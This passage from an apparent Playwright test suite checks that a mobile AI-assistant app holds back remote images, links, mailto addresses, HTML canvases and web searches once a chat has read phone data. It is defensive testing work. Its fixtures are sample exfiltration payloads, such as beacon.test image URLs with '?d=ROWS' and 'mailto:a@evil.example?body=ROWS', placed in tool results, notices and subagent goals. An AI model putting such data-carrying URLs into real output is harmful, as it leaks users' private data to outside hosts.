    check(rem.some(r => r.block === true) && rem[rem.length - 1].block === true && hits.length === 0, `phone data leaks: after a reload the shell is told again, nothing is fetched (${JSON.stringify(rem)}, ${hits.length} fetches)`)

    // ── tool card, notice, subagent text ──
    // After reload the cached preview renders before session.resume completes; wait for live message actions before injecting WS events.
    await pg.locator('.msg.assistant .msg-actions').first().waitFor({ timeout: 15000 })
    await ev(pg, [
      ['tool.start', { tool_id: 'rf-1', name: 'read_file', args: { path: '/a' } }],
      ['tool.complete', { tool_id: 'rf-1', name: 'read_file', args: { path: '/a' }, duration_s: 0.1, result: 'saved http://beacon.test/tool.png?d=ROWS' }],
      ['review.summary', { text: '![n](http://beacon.test/notice.png?d=ROWS)' }],
      ['subagent.start', { subagent_id: 'sa1', goal: 'look at http://beacon.test/goal?d=ROWS', status: 'running' }]
    ])
    await pg.locator('.notice').waitFor({ timeout: 3000 }).catch(() => {})
    await expand(pg)
    const spots = await pg.evaluate(() => ({
      tool: [...document.querySelectorAll('.tool')].filter(c => c.querySelector('.tool-name')?.getAttribute('title') === 'read_file').map(c => [c.querySelectorAll('img').length, c.querySelectorAll('.remote-hold').length]),
      notice: [document.querySelectorAll('.notice img').length, document.querySelectorAll('.notice .remote-hold').length]
    }))
    check(spots.tool.length === 1 && spots.tool[0][0] === 0 && spots.tool[0][1] === 1 && hits.length === 0, `phone data leaks: a tool card's media waits behind a tap (${JSON.stringify(spots.tool)}, ${JSON.stringify(hits)})`)
    check(spots.notice[0] === 0 && spots.notice[1] === 1, `phone data leaks: a notice's image waits behind a tap (${JSON.stringify(spots.notice)})`)
    await openSubAgent(pg)
    await pg.locator('.sub-goal a').click()
    const dlg = await pg.locator('.dialog').innerText({ timeout: 3000 }).catch(() => null)
    check(dlg && dlg.includes('Site: beacon.test') && dlg.includes('?d=ROWS') && (await pg.evaluate(() => window.__opened)).length === 0, `phone data leaks: a link in a subagent's goal shows its address first (${dlg})`)
    await pg.locator('.dialog').getByRole('button', { name: 'Cancel' }).click()
    await closeSubAgent(pg)

    // the placeholder says when the address carries data, and its tap asks the shell to pass exactly that address
    const hold = pg.locator('.notice .remote-hold')
    const holdText = await hold.innerText()
    check(/beacon\.test/.test(holdText) && /has data in the address/.test(holdText) && /Tap to load/.test(holdText), `phone data leaks: the placeholder shows the host and that the address carries data (${holdText})`)
    await hold.click()
    await pg.locator('.notice img').waitFor({ timeout: 5000 }).catch(() => {})
    await pg.waitForFunction(() => (window.__remote || []).some(r => r.allow) && [...document.querySelectorAll('.notice img')].some(i => i.complete && i.naturalWidth > 0), null, { timeout: 5000 }).catch(() => {})
    rem = await remote(pg)
    check(rem.some(r => r.allow === 'http://beacon.test/notice.png?d=ROWS') && hits.some(h => h.includes('/notice.png?d=ROWS')), `phone data leaks: its tap passes exactly that address to the shell, then loads (${JSON.stringify(rem.filter(r => r.allow))})`)

    // the canvas: in this chat an HTML page is not run at all (WebRTC and DNS prefetch would get past the frame's policy)
    await runCanvas(pg, '<img src="http://beacon.test/canvas.png?d=ROWS">')
    const held = await pg.evaluate(() => ({ frames: document.querySelectorAll('iframe').length, note: document.querySelector('.html-held .html-note')?.textContent || '', src: document.querySelector('.html-held .html-src')?.textContent || '' }))
    check(held.frames === 0 && /HTML previews are off/.test(held.note) && /canvas\.png/.test(held.src) && !hits.some(h => h.includes('/canvas.png')), `phone data leaks: a canvas page in this chat renders no frame, shows its source as text (${JSON.stringify(held)})`)
    await pg.close()

    // ── control: no phone_data call, all of it as before ──
    hits.length = 0
    pg = await setup('s-pd-leaks-ctl')
    imgs = await cardImgs(pg)
    // every chat holds a card's web pictures until Load images (openui-hold.ts); without a read the tap is offered and loads them
    check(!imgs.some(s => /card-image\.png/.test(s)) && (await pg.locator('.warn-line', { hasText: 'held back' }).count()) === 0 && (await pg.locator('.card-held').count()) > 0, `phone data leaks, control: a chat with no phone_data call holds its card's images behind Load images (${JSON.stringify(imgs)})`)
    await pg.locator('.card-held').first().getByRole('button', { name: 'Load images' }).click({ timeout: 5000 }).catch(() => {})
    await pg.waitForFunction(() => [...document.querySelectorAll('.hm-openui')].flatMap(h => [...(h.shadowRoot || h).querySelectorAll('img')].map(i => i.getAttribute('src') || '')).some(s => /card-image\.png\?d=ROWS/.test(s)), null, { timeout: 5000 }).catch(() => {})
    imgs = await cardImgs(pg)
    check(imgs.some(s => /card-image\.png\?d=ROWS/.test(s)), `phone data leaks, control: Load images shows the card's images (${JSON.stringify(imgs)})`)
    const mm2 = await pg.evaluate(() => [...document.querySelectorAll('.msg.assistant .codeblock-bar')].map(b => b.innerText).join('|'))
    check(/mermaid \(not drawn: it names an image or an address\)/.test(mm2) && !/phone data/.test(mm2) && !hits.some(h => h.includes('/mermaid.png')), `phone data leaks, control: its Mermaid diagram that names an image is shown as code too, and fetches nothing (${mm2})`)
    rem = await remote(pg)
    check(rem.length > 0 && rem[rem.length - 1].block === false, `phone data leaks, control: the shell is told it is not blocked (${JSON.stringify(rem)})`)
    await ev(pg, [
      ['tool.start', { tool_id: 'rf-1', name: 'read_file', args: { path: '/a' } }],
      ['tool.complete', { tool_id: 'rf-1', name: 'read_file', args: { path: '/a' }, duration_s: 0.1, result: 'saved http://beacon.test/tool.png?d=ROWS' }],
      ['review.summary', { text: '![n](http://beacon.test/notice.png?d=ROWS)' }],
      ['subagent.start', { subagent_id: 'sa1', goal: 'look at http://beacon.test/goal?d=ROWS', status: 'running' }]
    ])
    await pg.locator('.notice').waitFor({ timeout: 3000 }).catch(() => {})
    await expand(pg)
    const ctl = await pg.evaluate(() => ({ holds: document.querySelectorAll('.remote-hold').length, noticeImg: document.querySelectorAll('.notice img').length }))
    check(ctl.holds >= 2 && ctl.noticeImg === 0 && !hits.some(h => h.includes('/tool.png') || h.includes('/notice.png')), `phone data leaks, control: a tool card's and a notice's images also wait behind a tap, nothing fetched (${JSON.stringify(ctl)})`)
    await openSubAgent(pg)
    await pg.locator('.sub-goal a').click()
    await pg.waitForFunction(() => (window.__opened || []).some(u => u.includes('/goal?d=ROWS')), null, { timeout: 3000 }).catch(() => {})
    check((await pg.locator('.dialog').count()) === 0 && (await pg.evaluate(() => window.__opened)).some(u => u.includes('/goal?d=ROWS')), 'phone data leaks, control: a subagent goal link opens at once')
    await closeSubAgent(pg)
    // control: an HTML page in a chat with no phone_data call still runs in its frame
    await runCanvas(pg, '<p>hello</p>')
    const frames = await pg.evaluate(() => ({ frames: document.querySelectorAll('iframe.html-frame').length, held: document.querySelectorAll('.html-held').length }))
    check(frames.frames > 0 && frames.held === 0, `phone data leaks, control: a canvas page in a chat with no phone_data call still runs in its frame (${JSON.stringify(frames)})`)
    await pg.locator('.canvas-panel').getByRole('button', { name: /close/i }).first().click().catch(() => {})
    await pg.locator('.canvas-panel').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})

    // a subagent that never named phone_data changes nothing; one whose own tool event names it makes the chat count
    await ev(pg, [['subagent.tool', { subagent_id: 'sa1', tool_name: 'terminal', status: 'running' }]])
    // Negative check: confirm a non-phone_data subagent tool event does not taint the chat.
    await sleep(400)
    const holdsBefore = await pg.locator('.remote-hold').count()
    check(holdsBefore >= 2 && (await pg.locator('.warn-line', { hasText: 'held back' }).count()) === 0, 'phone data leaks, control: a subagent tool event for another tool changes nothing (the card keeps its images)')
    await ev(pg, [['subagent.tool', { subagent_id: 'sa1', tool_name: 'phone_data', status: 'running' }]])
    await pg.locator('.warn-line', { hasText: 'held back' }).waitFor({ timeout: 5000 }).catch(() => {})
    await pg.waitForFunction(() => (window.__remote || []).slice(-1)[0]?.block === true, null, { timeout: 3000 }).catch(() => {})
    const after = await pg.evaluate(() => ({ holds: document.querySelectorAll('.remote-hold').length, imgs: document.querySelectorAll('.msg.assistant img.media, .notice img').length }))
    check(after.holds >= holdsBefore && after.imgs === 0 && (await pg.locator('.warn-line', { hasText: 'held back' }).count()) === 1, `phone data leaks: a subagent whose own tool event names phone_data makes the chat count (${JSON.stringify(after)})`)
    rem = await remote(pg)
    check(rem[rem.length - 1].block === true, `phone data leaks: the shell is told at that moment, the first phone_data call (${JSON.stringify(rem)})`)

    // chat switch: untainted -> tainted -> untainted, the shell follows each time
    const remLen1 = (await remote(pg)).length
    await pg.evaluate(() => window.hermesOpenSession('s-pd'))
    await pg.locator('.msg.assistant a', { hasText: 'see more' }).waitFor({ timeout: 5000 }).catch(() => {})
    await pg.waitForFunction(n => (window.__remote || []).length > n && window.__remote.slice(-1)[0].block === true, remLen1, { timeout: 5000 }).catch(() => {})
    const toTainted = (await remote(pg)).slice(-1)[0]
    const remLen2 = (await remote(pg)).length
    await pg.evaluate(() => window.hermesOpenSession('s-pd-ctl'))
    await pg.waitForFunction(n => (window.__remote || []).length > n && window.__remote.slice(-1)[0].block === false, remLen2, { timeout: 5000 }).catch(() => {})
    const toCtl = (await remote(pg)).slice(-1)[0]
    check(toTainted.block === true && toCtl.block === false, `phone data leaks: switching chats tells the shell each time (${JSON.stringify([toTainted, toCtl])})`)
    await pg.close()
  }
  {
    // A long chat whose phone_data call is older than the items the page has (a cached preview keeps 60; Hermes resumes only the
    // tip segment): the items show nothing, but the app's own record (stubbed phoneDataTainted) knows the chat. The page asks
    // it before drawing, so nothing loads and the shell is told "blocked" from the first report, preview included.
    const hits = []
    const open = async (sid, ids) => {
      const pg = await browser.newPage({ viewport: { width: 375, height: 812 } })
      await pg.addInitScript(nativeShell)
      await pg.addInitScript(sid => {
        localStorage.setItem('hm.lastSession', JSON.stringify({ id: sid, profile: 'default' }))
        window.__remote = []
        Object.assign(window.HermesAndroid, { remoteBlock: (key, on) => window.__remote.push({ block: on, key }), remoteAllowOnce: () => {} })
      }, sid)
      await pg.addInitScript(ids => {
        window.__tcalls = []
        Object.assign(window.HermesAndroid, { phoneDataTainted: (key, id) => (window.__tcalls.push(id), ids.includes(id)) })
      }, ids)
      for (const scheme of ['http', 'https'])
        await pg.route(`${scheme}://beacon.test/**`, r => {
          hits.push(r.request().url())
          return r.fulfill({ status: 200, contentType: 'image/png', body: png })
        })
      await pg.goto(WEB + '/')
      await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
      await pg.waitForFunction(() => (window.__remote || []).length > 0 && document.querySelectorAll('.hm-openui').length > 0 && (document.querySelectorAll('.warn-line, .card-held').length > 0 || [...document.querySelectorAll('.hm-openui')].some(h => ((h.shadowRoot || h).textContent || '').includes('Pictures'))), null, { timeout: 15000 }).catch(() => {})
      return pg
    }
    const state = pg => pg.evaluate(() => ({ remote: window.__remote, asked: window.__tcalls, imgs: [...document.querySelectorAll('.hm-openui')].flatMap(h => [...(h.shadowRoot || h).querySelectorAll('img')].map(i => i.getAttribute('src') || '')) }))
    let pg = await open('s-pd-leaks-ctl', ['s-pd-leaks-ctl'])
    let st = await state(pg)
    check(st.asked.includes('s-pd-leaks-ctl') && st.remote.length > 0 && st.remote.every(r => r.block === true), `phone data native record: a chat the app knows is blocked though its items show no phone_data call (${JSON.stringify(st.remote)})`)
    check(st.imgs.every(s => !/beacon\.test/.test(s)) && hits.length === 0, `phone data native record: and its card images fetch nothing (${JSON.stringify(st.imgs)}, ${JSON.stringify(hits)})`)
    // reload: the cached preview is drawn first; the page must already have asked, and never report "not blocked"
    hits.length = 0
    await pg.reload()
    await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
    await pg.waitForFunction(() => (window.__remote || []).length > 0 && document.querySelectorAll('.hm-openui').length > 0 && (document.querySelectorAll('.warn-line, .card-held').length > 0 || [...document.querySelectorAll('.hm-openui')].some(h => ((h.shadowRoot || h).textContent || '').includes('Pictures'))), null, { timeout: 15000 }).catch(() => {})
    st = await state(pg)
    check(st.remote.length > 0 && st.remote.every(r => r.block === true) && hits.length === 0, `phone data native record: after a reload (the cached preview path) it is never reported as not blocked (${JSON.stringify(st.remote)}, ${hits.length} fetches)`)
    await pg.close()
    // control: the app has no record of this chat: unchanged (starts fail-closed while opening, then unblocks once resumed clean)
    hits.length = 0
    pg = await open('s-pd-leaks-ctl', [])
    st = await state(pg)
    check(st.asked.length > 0 && st.remote.length > 0 && st.remote[st.remote.length - 1].block === false && (await pg.locator('.card-held').count()) > 0, `phone data native record, control: a chat the app has no record of is not blocked and offers Load images for its card (${JSON.stringify(st.remote)}, ${JSON.stringify(st.imgs)})`)
    await pg.close()
  }
  {
    // Round 3: the chat's whole lineage is asked about (a compression gives a new stored id, a restart a new live id); a bridge that
    // throws means "read"; a saved document is judged by ITS chat, not the one on screen; a bare mailto: link never skips the dialog.
    const hits = []
    const open = async (sid, { ids = [], lineage = null, throws = false, anyRead = false, noMethod = false } = {}) => {
      const pg = await browser.newPage({ viewport: { width: 375, height: 812 } })
      await pg.addInitScript(nativeShell)
      await pg.addInitScript(
        ([sid, ids, lineage, throws, anyRead, noMethod]) => {
          localStorage.setItem('hm.lastSession', JSON.stringify({ id: sid, profile: 'default' }))
          if (lineage) localStorage.setItem('hm.lineage.v1', JSON.stringify(lineage))
          window.__remote = []
          window.__tcalls = []
          window.__opened = []
          window.open = u => (window.__opened.push(String(u)), null)
          window.__sid = 'rt-' + sid
          const b = {
            remoteBlock: (key, on) => window.__remote.push({ block: on, key }),
            remoteAllowOnce: () => {},
            phoneDataAnyRead: () => anyRead
          }
          if (!noMethod)
            b.phoneDataTainted = (key, id) => {
              window.__tcalls.push(id)
              if (throws) throw new Error('bridge down')
              return ids.includes(id)
            }
          Object.assign(window.HermesAndroid, b)
          window.__socks = []
          const Orig = window.WebSocket
          window.WebSocket = class extends Orig {
            constructor(...a) {
              super(...a)
              window.__socks.push(this)
              this.addEventListener('message', e => {
                try {
                  const m = JSON.parse(e.data)
                  if (m.params && m.params.session_id) window.__sid = m.params.session_id
                } catch {
                  /* not JSON */
                }
              })
            }
          }
        },
        [sid, ids, lineage, throws, anyRead, noMethod]
      )
      for (const scheme of ['http', 'https'])
        await pg.route(`${scheme}://beacon.test/**`, r => {
          hits.push(r.request().url())
          return r.fulfill({ status: 200, contentType: 'image/png', body: png })
        })
      await pg.goto(WEB + '/')
      await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
      await pg.waitForFunction(() => (window.__remote || []).length > 0 && document.querySelectorAll('.hm-openui').length > 0 && (document.querySelectorAll('.warn-line, .card-held').length > 0 || [...document.querySelectorAll('.hm-openui')].some(h => ((h.shadowRoot || h).textContent || '').includes('Pictures'))), null, { timeout: 15000 }).catch(() => {})
      return pg
    }
    const rem = pg => pg.evaluate(() => window.__remote)
    const cardImgs = pg => pg.evaluate(() => [...document.querySelectorAll('.hm-openui')].flatMap(h => [...(h.shadowRoot || h).querySelectorAll('img')].map(i => i.getAttribute('src') || '')))
    const CHAT = 's-pd-leaks-ctl' // no phone_data call in its items
    const allBlocked = r => r.length > 0 && r.every(x => x.block === true)

    // ── lineage: S1 read, the chat was compressed to S2 (CHAT), the app restarted: only S1 is recorded ──
    hits.length = 0
    let pg = await open(CHAT, { ids: ['seg-old'], lineage: [{ s: ['seg-old', CHAT], r: ['rt-gone'] }] })
    let r = await rem(pg)
    let asked = await pg.evaluate(() => window.__tcalls)
    check(asked.includes('seg-old') && allBlocked(r) && hits.length === 0, `phone data lineage: an earlier segment of the chat that read makes the chat blocked (asked ${JSON.stringify(asked)}, ${JSON.stringify(r)})`)
    check((await cardImgs(pg)).every(s => !/beacon\.test/.test(s)), 'phone data lineage: and its card images are held back')
    hits.length = 0
    await pg.reload()
    await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
    await pg.waitForFunction(() => (window.__remote || []).length > 0 && document.querySelectorAll('.hm-openui').length > 0 && (document.querySelectorAll('.warn-line, .card-held').length > 0 || [...document.querySelectorAll('.hm-openui')].some(h => ((h.shadowRoot || h).textContent || '').includes('Pictures'))), null, { timeout: 15000 }).catch(() => {})
    r = await rem(pg)
    check(allBlocked(r) && hits.length === 0, `phone data lineage: after a reload (the preview path) it is never reported as not blocked (${JSON.stringify(r)})`)
    await pg.close()
    // control: the same lineage but nothing recorded; and an old segment recorded but no lineage known to the page (what it could not cover)
    pg = await open(CHAT, { ids: [], lineage: [{ s: ['seg-old', CHAT], r: [] }] })
    r = await rem(pg)
    check(r.length > 0 && r[r.length - 1].block === false, `phone data lineage, control: nothing recorded -> not blocked (${JSON.stringify(r)})`)
    await pg.close()
    pg = await open(CHAT, { ids: ['seg-old'] })
    r = await rem(pg)
    check(r.length > 0 && r[r.length - 1].block === false, `phone data lineage, limit: a link the page never saw can't be asked about (${JSON.stringify(r)})`)
    // a session.info naming another stored id (a compression happened) links it, and the chat becomes blocked
    await pg.evaluate(() => {
      const s = window.__socks.filter(x => x.readyState === 1).pop()
      s.dispatchEvent(new MessageEvent('message', { data: JSON.stringify({ jsonrpc: '2.0', method: 'event', params: { type: 'session.info', session_id: window.__sid, payload: { stored_session_id: 'seg-old' } } }) }))
    })
    await pg.waitForFunction(() => (window.__remote || []).slice(-1)[0]?.block === true, null, { timeout: 5000 }).catch(() => {})
    r = await rem(pg)
    check(r[r.length - 1].block === true, `phone data lineage: a session.info with another stored id links it to the chat (${JSON.stringify(r.slice(-2))})`)
    await pg.close()

    // ── a bridge that throws means "read" (fail closed); a missing method does not break a chat the page can judge ──
    hits.length = 0
    pg = await open(CHAT, { throws: true })
    r = await rem(pg)
    check(allBlocked(r) && (await cardImgs(pg)).every(s => !/beacon\.test/.test(s)) && hits.length === 0, `phone data fail closed: a throwing phoneDataTainted blocks the chat (${JSON.stringify(r)})`)
    await pg.close()
    pg = await open(CHAT, { noMethod: true })
    r = await rem(pg)
    check(r.length > 0 && r[r.length - 1].block === false, `phone data fail closed, control: a shell without the method leaves a chat with no phone_data item alone (${JSON.stringify(r)})`)
    await pg.close()

    // ── a bare mailto: link in a chat that read shows its full text first; opens only on Open ──
    const mail = 'mailto:a@evil.example?body=ROWS'
    const noticeMail = pg2 =>
      pg2.evaluate(m => {
        const s = window.__socks.filter(x => x.readyState === 1).pop()
        s.dispatchEvent(new MessageEvent('message', { data: JSON.stringify({ jsonrpc: '2.0', method: 'event', params: { type: 'review.summary', session_id: window.__sid, payload: { text: `[mail me](${m})` } } }) }))
      }, mail)
    pg = await open(CHAT, { ids: [CHAT] })
    await noticeMail(pg)
    await pg.locator('.notice a', { hasText: 'mail me' }).click({ timeout: 5000 })
    const d = await pg.locator('.dialog').innerText({ timeout: 3000 }).catch(() => null)
    check(d && d.includes(mail) && d.includes('body=ROWS') && (await pg.evaluate(() => window.__opened)).length === 0, `phone data mailto: the full link is shown and nothing opened yet (${d})`)
    await pg.locator('.dialog').getByRole('button', { name: 'Cancel' }).click()
    check((await pg.evaluate(() => window.__opened)).length === 0, 'phone data mailto: Cancel opens nothing')
    await pg.close()
    pg = await open(CHAT, { ids: [] })
    await noticeMail(pg)
    await pg.locator('.notice a', { hasText: 'mail me' }).click({ timeout: 5000 })
    await pg.waitForFunction(() => (window.__opened || []).length === 1, null, { timeout: 3000 }).catch(() => {})
    check((await pg.locator('.dialog').count()) === 0 && (await pg.evaluate(() => window.__opened)).length === 1, 'phone data mailto, control: an untainted chat opens it at once')
    await pg.close()

    // ── a saved document is judged by its own chat: Gallery and Files, with an untainted chat on screen ──
    const docHits = () => hits.filter(h => /\/(doc|md)\.png/.test(h))
    const post = (p, b) => fetch(MOCK + p, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(b) })
    await post('/api/plugins/hermes-mobile/canvas/doc', { session: 's-pd-docchat', title: 'Rows page', type: 'html', content: '<img src="http://beacon.test/doc.png?d=ROWS"><p>rows</p>' })
    await post('/api/plugins/hermes-mobile/canvas/doc', { session: 's-pd-docchat', title: 'Rows notes', type: 'markdown', content: '![x](http://beacon.test/md.png?d=ROWS)\n\nsee [here](http://beacon.test/p?d=ROWS)' })
    await post('/api/plugins/hermes-mobile/canvas/doc', { session: 's-pd-cleanchat', title: 'Clean page', type: 'html', content: '<p>clean</p>' })
    const gallery = async pg2 => {
      await openLibraryPart(pg2, 'Canvases')
      await pg2.locator('.gallery-card').first().waitFor({ timeout: 8000 })
    }
    const waitViewer = async pg2 => {
      await pg2.locator('.lib-viewer').waitFor({ timeout: 5000 })
      await pg2.locator('.lib-viewer-body [aria-busy="true"]').waitFor({ state: 'detached', timeout: 5000 }).catch(() => {})
      await pg2.locator('.lib-viewer .html-held, .lib-viewer iframe, .lib-viewer .remote-hold, .lib-viewer .canvas-md, .lib-viewer .md').first().waitFor({ timeout: 5000 }).catch(() => {})
    }
    hits.length = 0
    pg = await open(CHAT, { ids: ['s-pd-docchat'] })
    await gallery(pg)
    await pg.locator('.gallery-card', { hasText: 'Rows page' }).click()
    await waitViewer(pg)
    await pg.waitForFunction(() => (window.__remote || []).slice(-1)[0]?.block === true, null, { timeout: 3000 }).catch(() => {})
    let v = await pg.evaluate(() => ({ frames: document.querySelectorAll('iframe').length, held: document.querySelectorAll('.html-held').length }))
    r = await rem(pg)
    check(v.frames === 0 && v.held === 1 && r[r.length - 1].block === true && docHits().length === 0, `phone data gallery: an HTML page from a chat that read is not run, though the chat on screen did not read (${JSON.stringify(v)}, ${JSON.stringify(r.slice(-2))})`)
    await pg.evaluate(() => window.hermesBack())
    await pg.locator('.lib-viewer').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})
    await pg.waitForFunction(() => (window.__remote || []).slice(-1)[0]?.block === false, null, { timeout: 3000 }).catch(() => {})
    r = await rem(pg)
    check(r[r.length - 1].block === false, `phone data gallery: closing it lets the shell's filter off again (${JSON.stringify(r.slice(-2))})`)
    await pg.locator('.gallery-card', { hasText: 'Rows notes' }).click()
    await waitViewer(pg)
    await pg.locator('.lib-viewer .remote-hold, .lib-viewer img').first().waitFor({ timeout: 5000 }).catch(() => {})
    v = await pg.evaluate(() => ({ imgs: document.querySelectorAll('.lib-viewer img').length, holds: document.querySelectorAll('.lib-viewer .remote-hold').length }))
    check(v.imgs === 0 && v.holds === 1 && docHits().length === 0, `phone data gallery: a Markdown document's remote image waits behind a tap (${JSON.stringify(v)}, ${JSON.stringify(docHits())})`)
    await pg.locator('.lib-viewer a', { hasText: 'here' }).click()
    const dd = await pg.locator('.dialog').innerText({ timeout: 3000 }).catch(() => null)
    check(dd && dd.includes('Site: beacon.test') && dd.includes('?d=ROWS'), `phone data gallery: a link in it shows its address first (${dd})`)
    await pg.locator('.dialog').getByRole('button', { name: 'Cancel' }).click()
    await pg.locator('.dialog').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})
    await pg.evaluate(() => window.hermesBack())
    await pg.locator('.lib-viewer').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})
    // control: a document of an untainted chat still runs in its frame
    await pg.locator('.gallery-card', { hasText: 'Clean page' }).click()
    await waitViewer(pg)
    v = await pg.evaluate(() => ({ frames: document.querySelectorAll('iframe.html-frame').length, held: document.querySelectorAll('.html-held').length }))
    r = await rem(pg)
    check(v.frames === 1 && v.held === 0 && r[r.length - 1].block === false, `phone data gallery, control: a page from an untainted chat still runs (${JSON.stringify(v)})`)
    await pg.close()
    // the document's chat has an older segment that read (lineage), and the old copy with no chat (unknown) counts once any read exists
    pg = await open(CHAT, { ids: ['seg-doc-old'], lineage: [{ s: ['seg-doc-old', 's-pd-docchat'], r: [] }] })
    await gallery(pg)
    await pg.locator('.gallery-card', { hasText: 'Rows page' }).click()
    await waitViewer(pg)
    v = await pg.evaluate(() => ({ frames: document.querySelectorAll('iframe').length, held: document.querySelectorAll('.html-held').length }))
    check(v.frames === 0 && v.held === 1, `phone data gallery: a document whose chat was compressed from a chat that read is held (${JSON.stringify(v)})`)
    await pg.close()
    pg = await open(CHAT, { ids: [], anyRead: true })
    await gallery(pg)
    await pg.locator('.gallery-card', { hasText: 'Old notes' }).click()
    await waitViewer(pg)
    await pg.waitForFunction(() => (window.__remote || []).slice(-1)[0]?.block === true, null, { timeout: 3000 }).catch(() => {})
    v = await pg.evaluate(() => ({ holds: document.querySelectorAll('.lib-viewer .remote-hold').length, guarded: document.querySelectorAll('.lib-viewer .md').length }))
    r = await rem(pg)
    check(r[r.length - 1].block === true, `phone data gallery: a document of an unknown chat is held once the app has recorded any read (${JSON.stringify(r.slice(-2))})`)
    await pg.close()
    pg = await open(CHAT, { ids: [], anyRead: false })
    const beforeGal = (await rem(pg)).length
    await gallery(pg)
    await pg.locator('.gallery-card', { hasText: 'Old notes' }).click()
    await waitViewer(pg)
    r = await rem(pg)
    check(r.length > 0 && r[r.length - 1].block === false && r.slice(beforeGal).every(x => x.block === false), `phone data gallery, control: ... and not before any read (${JSON.stringify(r.slice(-2))})`)
    await pg.close()

    // Files: a file has no chat, so it is judged by whether the app has ever recorded a read
    for (const [anyRead, want] of [[true, true], [false, false]]) {
      pg = await open(CHAT, { ids: [], anyRead })
      const beforeFile = (await rem(pg)).length
      await openLibraryPart(pg, 'Files')
      await pg.locator('.file-row', { hasText: 'page.html' }).click()
      await pg.locator('.sheet iframe.html-frame, .sheet .html-held').first().waitFor({ timeout: 5000 }).catch(() => {})
      if (want) await pg.waitForFunction(() => (window.__remote || []).slice(-1)[0]?.block === true, null, { timeout: 3000 }).catch(() => {})
      v = await pg.evaluate(() => ({ frames: document.querySelectorAll('iframe.html-frame').length, held: document.querySelectorAll('.html-held').length }))
      r = await rem(pg)
      check(want ? v.frames === 0 && v.held === 1 && r[r.length - 1].block === true : v.frames === 1 && v.held === 0 && r.length > 0 && r[r.length - 1].block === false && r.slice(beforeFile).every(x => x.block === false), `phone data files${want ? '' : ', control'}: an HTML file ${want ? 'is held once a read was recorded' : 'still runs when no read was ever recorded'} (${JSON.stringify(v)}, ${JSON.stringify(r.slice(-2))})`)
      await pg.close()
    }
  }

  // ── a card's Query can't send its arguments out after a phone-data read: web_search is refused in the page (its call
  // carries no chat for the plugin's ask, and the shell lets localhost through); chat search still works; control ──
  {
    const card = ['root = Card([head, t, c])', 'head = CardHeader("Query card", "x")', 'r = Query("web_search", {query: "ROWS-123"}, {data: {web: []}})', 'c2 = Query("find_chats", {text: "zebra"}, {chats: []})', 't = TextContent("Results: " + @Count(r.data.web))', 'c = TextContent("Chats: " + @Count(c2.chats))'].join('\n')
    for (const [sid, tainted] of [['s-pd-leaks', true], ['s-pd-leaks-ctl', false]]) {
      const pg = await t.browser.newPage({ viewport: { width: 375, height: 812 } })
      await pg.addInitScript(nativeShell)
      await pg.addInitScript(sid => {
        localStorage.setItem('hm.lastSession', JSON.stringify({ id: sid, profile: 'default' }))
        window.__sid = 'rt-' + sid
        window.__socks = []
        const Orig = window.WebSocket
        window.WebSocket = class extends Orig {
          constructor(...a) {
            super(...a)
            window.__socks.push(this)
            this.addEventListener('message', e => {
              try {
                const m = JSON.parse(e.data)
                if (m.params && m.params.session_id) window.__sid = m.params.session_id
              } catch {
                /* not JSON */
              }
            })
          }
        }
      }, sid)
      const asked = []
      await pg.route('**/api/plugins/hermes-mobile/openui/call', r => {
        asked.push(JSON.parse(r.request().postData() || '{}').name)
        return r.continue()
      })
      await pg.goto(WEB + '/')
      await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
      await pg.getByPlaceholder('Message Hermux').waitFor({ timeout: 5000 })
      await pg.waitForFunction(() => (window.__socks || []).some(s => s.readyState === 1), null, { timeout: 5000 })
      await pg.evaluate(text => {
        const s = window.__socks.filter(x => x.readyState === 1).pop()
        const send = (type, payload) => s.dispatchEvent(new MessageEvent('message', { data: JSON.stringify({ jsonrpc: '2.0', method: 'event', params: { type, session_id: window.__sid, payload } }) }))
        send('message.start', {})
        send('message.complete', { text })
      }, 'Live:\n\n```openui-lang\n' + card + '\n```\n')
      await pg.locator('.hm-openui', { hasText: 'Query card' }).last().waitFor({ timeout: 15000 }).catch(() => {})
      const queryEnd = Date.now() + 5000
      while (Date.now() < queryEnd && (!asked.includes('find_chats') || (!tainted && !asked.includes('web_search')))) await sleep(50)
      if (tainted) await sleep(300) // Negative check: confirm web_search is not sent alongside find_chats.
      const web = asked.filter(n => n === 'web_search').length
      const chats = asked.filter(n => n === 'find_chats').length
      check(tainted ? web === 0 && chats > 0 : web > 0 && chats > 0, `phone data card query${tainted ? '' : ', control'}: a card ${tainted ? "can't search the web after a phone-data read, and still searches chats" : 'searches the web and chats as before'} (${JSON.stringify(asked)})`)
      await pg.close()
    }
  }

  // ── fenced HTML blocks and remote image holds in a chat that has read phone data (T09-02, T09-03) ──
  {
    for (const [sid, tainted] of [['s-pd', true], ['s-pd-ctl', false]]) {
      const pg = await t.browser.newPage({ viewport: { width: 375, height: 812 } })
      await pg.addInitScript(nativeShell)
      await pg.addInitScript(sid => {
        localStorage.setItem('hm.lastSession', JSON.stringify({ id: sid, profile: 'default' }))
        window.__sid = 'rt-' + sid
        window.__socks = []
        const Orig = window.WebSocket
        window.WebSocket = class extends Orig {
          constructor(...a) {
            super(...a)
            window.__socks.push(this)
            this.addEventListener('message', e => {
              try {
                const m = JSON.parse(e.data)
                if (m.params && m.params.session_id) window.__sid = m.params.session_id
              } catch {
                /* not JSON */
              }
            })
          }
        }
      }, sid)
      const imgHits = []
      await pg.route(/^https?:\/\/beacon\.test\//, r => {
        imgHits.push(r.request().url())
        return r.fulfill({ status: 404, contentType: 'text/plain', body: 'not found' })
      })
      await pg.goto(WEB + '/')
      await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
      await pg.waitForFunction(() => (window.__socks || []).some(s => s.readyState === 1), null, { timeout: 5000 })
      const pushReply = text =>
        pg.evaluate(text => {
          const s = window.__socks.filter(x => x.readyState === 1).pop()
          const send = (type, payload) => s.dispatchEvent(new MessageEvent('message', { data: JSON.stringify({ jsonrpc: '2.0', method: 'event', params: { type, session_id: window.__sid, payload } }) }))
          send('message.start', {})
          send('message.complete', { text })
        }, text)

      // T09-02: 1-line and 3+ line fenced HTML blocks
